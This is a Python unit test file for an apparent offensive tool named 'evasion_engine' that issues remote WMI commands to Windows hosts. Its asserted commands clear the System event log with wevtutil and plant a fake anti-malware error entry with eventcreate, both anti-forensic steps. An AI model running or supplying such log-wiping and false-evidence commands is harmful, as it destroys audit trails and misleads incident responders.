import unittest
from unittest.mock import patch, MagicMock
import evasion_engine

class TestEvasionEngine(unittest.TestCase):

    @patch('evasion_engine.WMIEXEC')
    def test_clear_log(self, mock_wmiexec):
        # Arrange
        mock_executor = MagicMock()
        mock_wmiexec.return_value = mock_executor

        # Act
        with patch('sys.argv', ['evasion_engine.py', '127.0.0.1', '-u', 'user', '-p', 'pass', 'clear', 'System']):
            evasion_engine.main() # Replace with the actual main function if named differently

        # Assert
        mock_executor.set_command.assert_called_once_with('wevtutil.exe cl System')
        mock_executor.run.assert_called_once()

    @patch('evasion_engine.WMIEXEC')
    def test_plant_fake_entry(self, mock_wmiexec):
        # Arrange
        mock_executor = MagicMock()
        mock_wmiexec.return_value = mock_executor

        # Act
        with patch('sys.argv', ['evasion_engine.py', '127.0.0.1', '-u', 'user', '-p', 'pass', 'plant', 'Application']):
            evasion_engine.main() # Replace with the actual main function if named differently

        # Assert
        expected_command = "eventcreate.exe /l Application /t ERROR /so \"Kванмён Anti-Malware\" /id 7045 /d \"'System Integrity Scan failed. Details: 액세스 거부됨 (Access Denied). Suspected malware found: C:\\Windows\\temp\\b_155.dat'\""
        mock_executor.set_command.assert_called_once_with(expected_command)
        mock_executor.run.assert_called_once()

if __name__ == '__main__':
    unittest.main()
